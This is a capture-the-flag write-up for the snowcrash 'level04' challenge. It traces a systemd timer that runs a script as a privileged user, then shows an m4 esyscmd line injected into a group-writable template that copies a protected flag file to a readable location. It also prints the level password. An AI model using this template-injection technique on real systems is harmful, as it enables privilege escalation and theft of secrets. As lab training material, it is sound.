# Level04 - babel :

## 🔍 1. Looking for clues

In `/opt/snowcrash/level04/`, we found a script named `babel.sh` owned by **root** :

```bash
level04@snowcrash:~$ ls -la /opt/snowcrash/level04/
total 16
drwxr-xr-x  2 root root 4096 Jun  9 19:03 .
drwxr-xr-x 18 root root 4096 Jun  9 19:04 ..
-rwxr-xr-x  1 root root 4241 Jun  9 19:03 babel.sh
```

`babel.sh` defines its template and output directories (`TEMPLATE_DIR="/var/lib/babel/templates"` and `OUTPUT_DIR="/var/lib/babel"`), generates a web/proxy configuration from a template using m4, validates the result, and writes the output file. Running it directly as **level04** hits **Permission denied errors** on its log and output files, confirming that it relies on privileged execution rather than being run manually.

## 🔬 2. Analysis

Searching for `babel` paths across the system maps out the related files, logs, and systemd units :

```bash
level04@snowcrash:~$ find / -name "*babel*" 2>/dev/null
/var/log/babel
/var/log/babel/babel.log
/var/lib/babel
/etc/systemd/system/timers.target.wants/babel.timer
/etc/systemd/system/babel.service
/etc/systemd/system/babel.timer
/opt/snowcrash/level04/babel.sh
```

From the systemd units, `babel.service` runs with *User=flag04* and `babel.timer` triggers it every 30 seconds (*OnUnitActiveSec=30s*).

Checking our group memberships and the files under `/var/lib/babel/` shows that **level04** belongs to the babel group, which has full read/write permissions on `/var/lib/babel/templates` and `template.m4`:

```bash
level04@snowcrash:~$ id level04
uid=1005(level04) gid=1007(level04) groups=1007(level04),1001(levelgroup),987(babel)

level04@snowcrash:~$  ls -la /var/lib/babel/templates/
total 20
drwxrwxr-x 2 root    babel   4096 Nov 24 16:04 .
drwxr-xr-x 3 flag04  root    4096 Jun  9 19:04 ..
-rw-rw-r-- 1 root    babel   4837 Nov 24 16:04 template.m4
```

Inspecting `template.m4` and `babel.log` confirms that template.m4 uses m4 macros (define(...)dnl) and is processed by `babel.sh` under **flag04**'s privileges. Having unrestricted write access to template.m4 makes it the clear entry point.

## 🛠️ 3. Resolution

Since `babel.sh` evaluates `template.m4` with `m4` as `flag04`, we can use `esyscmd` inside template.m4 to execute a command under flag04's privileges and write the flag into a file inside the templates directory :

```m4
esyscmd(`cat /home/flag04/.flag > /var/lib/babel/templates/flag.txt')dnl
```

Once added to `template.m4`, we wait up to 30 seconds for the timer to trigger `babel.service`, then read `flag.txt` to retrieve the flag.

## 🔑 4. Validation

```bash
$ su level05
Password: ne2searoevaevoem4ov4ar8ap
level04@snowcrash:~$
```

**Flag / Password :** `ne2searoevaevoem4ov4ar8ap`

### 💡 Key Takeaway:
- The overall methodology here turns out to be quite close to **level03**: tracing a privileged periodic runner back to a group-writable input it processes leads straight to the entry point.